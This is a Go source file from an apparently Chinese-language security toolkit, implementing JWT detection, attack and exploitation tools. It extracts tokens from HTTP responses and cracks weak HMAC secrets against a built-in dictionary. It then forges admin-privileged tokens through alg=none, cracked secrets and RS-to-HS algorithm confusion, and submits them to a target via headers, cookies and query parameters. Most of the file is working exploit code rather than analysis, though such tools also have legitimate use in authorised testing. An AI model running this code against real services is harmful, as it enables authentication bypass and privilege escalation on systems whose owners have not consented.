package main

import (
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"hash"
	"net/http"
	"regexp"
	"strings"
	"time"
)

var reJWT = regexp.MustCompile(`eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*`)

type jwtTokenInfo struct {
	Raw         string
	HeaderRaw   string
	PayloadRaw  string
	Signature   string
	Header      map[string]any
	Claims      map[string]any
	HeaderJSON  string
	PayloadJSON string
	Algorithm   string
}

func decodeJWTPart(part string, dst map[string]any) (string, error) {
	raw, err := b64urlRaw(part)
	if err != nil {
		raw, err = base64.RawStdEncoding.DecodeString(strings.TrimRight(part, "="))
		if err != nil {
			return "", err
		}
	}
	if len(raw) > 64<<10 {
		return "", fmt.Errorf("JWT 段过大")
	}
	dec := json.NewDecoder(strings.NewReader(string(raw)))
	dec.UseNumber()
	if err := dec.Decode(&dst); err != nil {
		return "", err
	}
	return string(raw), nil
}

func decodeJWTToken(raw string) (*jwtTokenInfo, error) {
	raw = strings.TrimSpace(raw)
	raw = strings.TrimPrefix(raw, "Bearer ")
	raw = strings.TrimPrefix(raw, "bearer ")
	if len(raw) == 0 || len(raw) > 16384 {
		return nil, fmt.Errorf("JWT 长度无效")
	}
	parts := strings.Split(raw, ".")
	if len(parts) != 3 {
		return nil, fmt.Errorf("不是三段式 JWT")
	}
	info := &jwtTokenInfo{Raw: raw, HeaderRaw: parts[0], PayloadRaw: parts[1], Signature: parts[2]}
	hdr := map[string]any{}
	claims := map[string]any{}
	hj, err := decodeJWTPart(parts[0], hdr)
	if err != nil {
		return nil, fmt.Errorf("JWT header 无法解析")
	}
	pj, err := decodeJWTPart(parts[1], claims)
	if err != nil {
		return nil, fmt.Errorf("JWT payload 无法解析")
	}
	info.Header, info.Claims, info.HeaderJSON, info.PayloadJSON = hdr, claims, hj, pj
	if alg, ok := hdr["alg"].(string); ok {
		info.Algorithm = alg
	}
	return info, nil
}

func jwtTokensFromResponse(r *httpResult, param string) []string {
	var out []string
	add := func(s string) {
		for _, tok := range reJWT.FindAllString(s, 8) {
			out = append(out, tok)
		}
	}
	if r == nil {
		return out
	}
	add(r.Text)
	for _, vals := range r.Headers {
		for _, v := range vals {
			add(v)
		}
	}
	if param != "" {
		if u, err := validateHTTPURL(r.FinalURL); err == nil {
			add(u.Query().Get(param))
		}
	}
	return dedupeStrings(out)
}

func jwtAlgHash(alg string) func() hash.Hash {
	switch strings.ToUpper(alg) {
	case "HS256":
		return sha256.New
	case "HS384":
		return sha512.New384
	case "HS512":
		return sha512.New
	default:
		return nil
	}
}

func jwtCrackSecret(info *jwtTokenInfo) string {
	h := jwtAlgHash(info.Algorithm)
	if h == nil {
		return ""
	}
	sig, err := b64urlRaw(info.Signature)
	if err != nil || len(sig) == 0 {
		return ""
	}
	msg := info.HeaderRaw + "." + info.PayloadRaw
	for _, secret := range jwtWeakSecrets {
		mac := hmac.New(h, []byte(secret))
		mac.Write([]byte(msg))
		if hmac.Equal(sig, mac.Sum(nil)) {
			return secret
		}
	}
	return ""
}

func jwtEncodePart(v any) string {
	b, _ := json.Marshal(v)
	return b64urlEncode(b)
}

func jwtCloneMap(m map[string]any) map[string]any {
	out := map[string]any{}
	for k, v := range m {
		out[k] = v
	}
	return out
}

func jwtPrivilegeClaims(claims map[string]any) map[string]any {
	out := jwtCloneMap(claims)
	out["sub"] = "admin"
	out["role"] = "admin"
	out["roles"] = []any{"admin"}
	out["is_admin"] = true
	out["admin"] = true
	out["user"] = "admin"
	return out
}

func jwtSignWithSecret(info *jwtTokenInfo, claims map[string]any, alg, secret string) string {
	hdr := jwtCloneMap(info.Header)
	hdr["alg"] = alg
	if _, ok := hdr["typ"]; !ok {
		hdr["typ"] = "JWT"
	}
	headerPart := jwtEncodePart(hdr)
	payloadPart := jwtEncodePart(claims)
	msg := headerPart + "." + payloadPart
	switch strings.ToLower(alg) {
	case "none":
		return msg + "."
	}
	h := jwtAlgHash(alg)
	if h == nil {
		return msg + "."
	}
	mac := hmac.New(h, []byte(secret))
	mac.Write([]byte(msg))
	return msg + "." + b64urlEncode(mac.Sum(nil))
}

func jwtClockClaims(claims map[string]any) []string {
	var issues []string
	now := time.Now().Unix()
	if v, ok := claims["exp"]; ok {
		if n, ok := toFloat(v); ok {
			if int64(n) < now {
				issues = append(issues, fmt.Sprintf("exp 已过期（%d < %d）", int64(n), now))
			}
		}
	}
	if v, ok := claims["nbf"]; ok {
		if n, ok := toFloat(v); ok && int64(n) > now {
			issues = append(issues, "nbf 在未来")
		}
	}
	for _, key := range []string{"password", "passwd", "secret", "api_key", "apikey", "token"} {
		if _, ok := claims[key]; ok {
			issues = append(issues, "payload 含敏感声明: "+key)
		}
	}
	return issues
}

func jwtTryToken(ctx context.Context, s *httpSession, rawURL, token, param string) (bool, string, int, string) {
	base := s.get(ctx, rawURL, nil)
	if !respOK(base) {
		return false, "", 0, ""
	}
	type vector struct {
		name    string
		url     string
		headers map[string]string
	}
	vecs := []vector{
		{"Authorization: Bearer", rawURL, map[string]string{"Authorization": "Bearer " + token}},
		{"X-Auth-Token", rawURL, map[string]string{"X-Auth-Token": token}},
		{"Cookie token", rawURL, map[string]string{"Cookie": "token=" + token + "; jwt=" + token + "; access_token=" + token}},
	}
	p := strings.TrimSpace(param)
	if p == "" {
		p = "token"
	}
	if u, err := buildURLParam(rawURL, p, token); err == nil {
		vecs = append(vecs, vector{"query " + p, u, nil})
	}
	baseProtected := looksProtectedResponse(base)
	baseLow := strings.ToLower(base.Text)
	for _, v := range vecs {
		r := s.get(ctx, v.url, v.headers)
		if !respOK(r) || r.Status < 200 || r.Status >= 300 {
			continue
		}
		low := strings.ToLower(r.Text)
		if low == baseLow {
			continue
		}
		accepted := false
		if baseProtected && !looksProtectedResponse(r) && !looksLikeLoginBody(r.Text) {
			accepted = true
		}
		if !accepted {
			for _, marker := range []string{`"admin":true`, `"is_admin":true`, `"role":"admin"`, "dashboard", "welcome"} {
				if strings.Contains(low, marker) && !strings.Contains(baseLow, marker) {
					accepted = true
					break
				}
			}
		}
		if accepted {
			return true, v.name, r.Status, respPreview(r, 120)
		}
	}
	return false, "", 0, ""
}

func jwtExplainToken(info *jwtTokenInfo, tokenIndex int, res map[string]any) {
	issues := jwtClockClaims(info.Claims)
	if strings.EqualFold(info.Algorithm, "none") || info.Algorithm == "" {
		issues = append(issues, "alg 为 none/缺失")
		addFinding(res, findingSpec{
			Type: "jwt_none_algorithm", Severity: "high", Title: fmt.Sprintf("JWT #%d 使用 alg=none", tokenIndex),
			URL: res["url"].(string), Evidence: "header.alg=" + info.Algorithm,
			ConfidenceScore: 0.9,
		})
	}
	if secret := jwtCrackSecret(info); secret != "" {
		issues = append(issues, "弱密钥可被破解")
		addFinding(res, findingSpec{
			Type: "jwt_weak_secret", Severity: "critical", Title: fmt.Sprintf("JWT #%d 使用弱密钥", tokenIndex),
			URL: res["url"].(string), Evidence: "HMAC 密钥命中内置弱密钥字典",
			ConfidenceScore: 0.95,
			Details:         map[string]any{"secret": secret, "algorithm": info.Algorithm},
		})
		res["cracked_secret"] = secret
	}
	if kid, ok := info.Header["kid"].(string); ok && (strings.Contains(kid, "..") || strings.ContainsAny(kid, "/\\")) {
		addFinding(res, findingSpec{
			Type: "jwt_kid_traversal", Severity: "medium", Title: fmt.Sprintf("JWT #%d kid 含路径特征", tokenIndex),
			URL: res["url"].(string), Evidence: "kid=" + sanitizePreview(kid, 80),
			ConfidenceScore: 0.55,
		})
	}
	for _, issue := range issues {
		if strings.HasPrefix(issue, "payload 含敏感声明") {
			addFinding(res, findingSpec{
				Type: "jwt_sensitive_claim", Severity: "medium", Title: fmt.Sprintf("JWT #%d %s", tokenIndex, issue),
				URL: res["url"].(string), Evidence: sanitizePreview(info.PayloadJSON, 120),
				ConfidenceScore: 0.6,
			})
		}
	}
}

func jwtRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := strings.TrimSpace(args.str("param", ""))
	res := newResult("jwt", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["tokens"] = []map[string]any{}
	var tokens []string
	if tok := strings.TrimSpace(args.str("token", "")); tok != "" {
		tokens = append(tokens, tok)
	}
	resp := s.get(ctx, rawURL, nil)
	if !respOK(resp) {
		return nil, requireReachable(resp)
	}
	tokens = dedupeStrings(append(tokens, jwtTokensFromResponse(resp, param)...))
	infos := []map[string]any{}
	if len(tokens) == 0 {
		res["notes"] = []string{"未在响应中发现 JWT"}
	} else {
		for i, tok := range tokens {
			info, derr := decodeJWTToken(tok)
			if derr != nil {
				infos = append(infos, map[string]any{"valid": false, "error": derr.Error()})
				continue
			}
			entry := map[string]any{
				"valid":         true,
				"algorithm":     info.Algorithm,
				"header":        info.Header,
				"claims":        info.Claims,
				"preview":       sanitizePreview(info.PayloadJSON, 200),
				"has_signature": info.Signature != "",
			}
			if secret := jwtCrackSecret(info); secret != "" {
				entry["weak_secret"] = secret
			}
			entry["issues"] = jwtClockClaims(info.Claims)
			infos = append(infos, entry)
			jwtExplainToken(info, i+1, res)
		}
	}
	res["tokens"] = infos
	res["token_count"] = len(infos)
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func jwtAttackRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := strings.TrimSpace(args.str("param", ""))
	res := newResult("jwt-attack", rawURL)
	res["url"] = rawURL
	res["attacks"] = []map[string]any{}
	res["token_preview"] = ""
	base := s.get(ctx, rawURL, nil)
	if !respOK(base) {
		return nil, requireReachable(base)
	}
	var tokens []string
	if tok := strings.TrimSpace(args.str("token", "")); tok != "" {
		tokens = append(tokens, tok)
	} else {
		tokens = jwtTokensFromResponse(base, param)
	}
	if len(tokens) == 0 {
		res["notes"] = []string{"未发现可测试的 JWT"}
		return finishResult(res), nil
	}
	info, derr := decodeJWTToken(tokens[0])
	if derr != nil {
		return nil, invalidArgs("token 无法解析: " + derr.Error())
	}
	res["token_preview"] = sanitizePreview(info.HeaderJSON+"."+info.PayloadJSON, 220)
	res["algorithm"] = info.Algorithm
	claims := jwtCloneMap(info.Claims)
	privClaims := jwtPrivilegeClaims(info.Claims)
	attacks := []map[string]any{}
	record := func(name, token, note string) {
		accepted, vector, st, preview := jwtTryToken(ctx, s, rawURL, token, param)
		entry := map[string]any{
			"name": name, "tested": true, "accepted": accepted,
			"vector": vector, "status": st, "preview": preview, "note": note,
		}
		attacks = append(attacks, entry)
		if accepted {
			addFinding(res, findingSpec{
				Type: "jwt_attack", Severity: "critical", Title: "JWT 攻击成功: " + name,
				URL: rawURL, Payload: sanitizePreview(token, 120),
				Evidence:        fmt.Sprintf("通过 %s 提交伪造 Token，服务端返回 %d", vector, st),
				ConfidenceScore: 0.9,
				Details:         map[string]any{"vector": vector, "forged_token": token},
			})
			res["forged_token"] = token
			res["accepted_vector"] = vector
		}
	}
	for _, alg := range []string{"none", "None", "NONE"} {
		tok := jwtSignWithSecret(info, claims, alg, "")
		record("alg-none", tok, "alg="+alg+" 空签名")
		if res["vulnerable"].(bool) {
			break
		}
	}
	if !res["vulnerable"].(bool) {
		tok := jwtSignWithSecret(info, privClaims, "none", "")
		record("alg-none-admin-claims", tok, "alg=none + 提权声明")
	}
	if !res["vulnerable"].(bool) {
		if secret := jwtCrackSecret(info); secret != "" {
			res["cracked_secret"] = secret
			addFinding(res, findingSpec{
				Type: "jwt_weak_secret", Severity: "critical", Title: "JWT 弱密钥可被破解",
				URL: rawURL, Evidence: "弱密钥命中字典，可离线伪造 Token",
				ConfidenceScore: 0.95,
				Details:         map[string]any{"secret": secret, "algorithm": info.Algorithm},
			})
			alg := info.Algorithm
			if alg == "" {
				alg = "HS256"
			}
			tok := jwtSignWithSecret(info, privClaims, alg, secret)
			record("weak-secret-admin-claims", tok, "使用破解密钥签名提权声明")
		}
	}
	if strings.HasPrefix(strings.ToUpper(info.Algorithm), "RS") && !res["vulnerable"].(bool) {
		for _, alg := range []string{"HS256", "HS384", "HS512"} {
			tok := jwtSignWithSecret(info, privClaims, alg, "secret")
			record("alg-confusion-"+alg, tok, "RS->HS 算法混淆（需公钥作为 HMAC 密钥时有效）")
			if res["vulnerable"].(bool) {
				break
			}
		}
	}
	res["attacks"] = attacks
	if !res["vulnerable"].(bool) {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func jwtExploitRun(ctx context.Context, args callArgs) (any, error) {
	rawURL := strings.TrimSpace(args.str("url", ""))
	if rawURL != "" {
		if _, err := validateHTTPURL(rawURL); err != nil {
			return nil, err
		}
	}
	token := strings.TrimSpace(args.str("token", ""))
	if token == "" && rawURL == "" {
		return nil, invalidArgs("需要 token 或 url")
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	res := newResult("jwt-exploit", rawURL)
	res["url"] = rawURL
	res["attacks"] = []map[string]any{}
	res["forged_tokens"] = map[string]string{}
	if token == "" {
		r := s.get(ctx, rawURL, nil)
		if !respOK(r) {
			return nil, requireReachable(r)
		}
		toks := jwtTokensFromResponse(r, strings.TrimSpace(args.str("param", "")))
		if len(toks) == 0 {
			res["notes"] = []string{"未在响应中发现 JWT"}
			return finishResult(res), nil
		}
		token = toks[0]
	} else {
		// Normalize a possibly prefixed Bearer token.
		token = strings.TrimSpace(strings.TrimPrefix(strings.TrimPrefix(token, "Bearer "), "bearer "))
	}
	info, derr := decodeJWTToken(token)
	if derr != nil {
		return nil, invalidArgs("token 无法解析: " + derr.Error())
	}
	res["token_preview"] = sanitizePreview(info.HeaderJSON+"."+info.PayloadJSON, 220)
	res["algorithm"] = info.Algorithm
	priv := jwtPrivilegeClaims(info.Claims)
	secret := jwtCrackSecret(info)
	if secret != "" {
		res["cracked_secret"] = secret
		addFinding(res, findingSpec{
			Type: "jwt_weak_secret", Severity: "critical", Title: "JWT 弱密钥破解成功",
			URL: rawURL, Evidence: "HMAC 密钥命中内置弱密钥字典",
			ConfidenceScore: 0.95,
			Details:         map[string]any{"secret": secret, "algorithm": info.Algorithm},
		})
	}
	forged := map[string]string{}
	noneTok := jwtSignWithSecret(info, priv, "none", "")
	forged["alg_none_admin"] = noneTok
	if secret != "" {
		alg := info.Algorithm
		if alg == "" {
			alg = "HS256"
		}
		forged["weak_secret_admin"] = jwtSignWithSecret(info, priv, alg, secret)
		forged["weak_secret_original"] = jwtSignWithSecret(info, info.Claims, alg, secret)
	}
	res["forged_tokens"] = forged
	res["forged_token"] = forged["weak_secret_admin"]
	if res["forged_token"] == "" {
		res["forged_token"] = noneTok
	}
	attacks := []map[string]any{}
	if rawURL != "" {
		for name, tok := range forged {
			accepted, vector, st, preview := jwtTryToken(ctx, s, rawURL, tok, strings.TrimSpace(args.str("param", "")))
			attacks = append(attacks, map[string]any{
				"name": name, "tested": true, "accepted": accepted,
				"vector": vector, "status": st, "preview": preview,
			})
			if accepted {
				addFinding(res, findingSpec{
					Type: "jwt_attack", Severity: "critical", Title: "JWT 伪造 Token 被接受: " + name,
					URL: rawURL, Evidence: fmt.Sprintf("通过 %s 提交，状态 %d", vector, st),
					ConfidenceScore: 0.92,
				})
				res["accepted_vector"] = vector
				break
			}
		}
	} else {
		for name := range forged {
			attacks = append(attacks, map[string]any{"name": name, "tested": false, "note": "未提供 url，仅离线生成"})
		}
	}
	res["attacks"] = attacks
	res["vulnerable"] = res["vulnerable"].(bool) || secret != ""
	if res["vulnerable"].(bool) {
		res["confidence"] = confLevel(res["confidence_score"].(float64))
	}
	return finishResult(res), nil
}

func jwtTools() []toolDef {
	return []toolDef{
		netTool("jwt", "JWT 检测分析（发现响应中的 JWT，解析头部/声明并检测弱密钥/alg=none）", []argSpec{
			urlArg(),
			optStr("param", "令牌所在参数/字段名（可选）"),
			optStr("token", "直接提供 JWT（可选）"),
		}, jwtRun),
		netTool("jwt-attack", "JWT 攻击（alg=none、弱密钥破解、算法混淆、提权声明）", []argSpec{
			urlArg(),
			optStr("token", "待测试 JWT（可选，默认从响应中提取）"),
			optStr("param", "提交/提取 Token 的参数名（可选）"),
		}, jwtAttackRun),
		netTool("jwt-exploit", "JWT 利用（弱密钥破解与伪造 Token，可向目标验证）", []argSpec{
			optStr("url", "目标 URL（可选，提供时验证伪造 Token）"),
			optStr("param", "Token 参数名（可选）"),
			optStr("token", "待利用 JWT（可选）"),
		}, jwtExploitRun),
	}
}

var _ = http.MethodGet
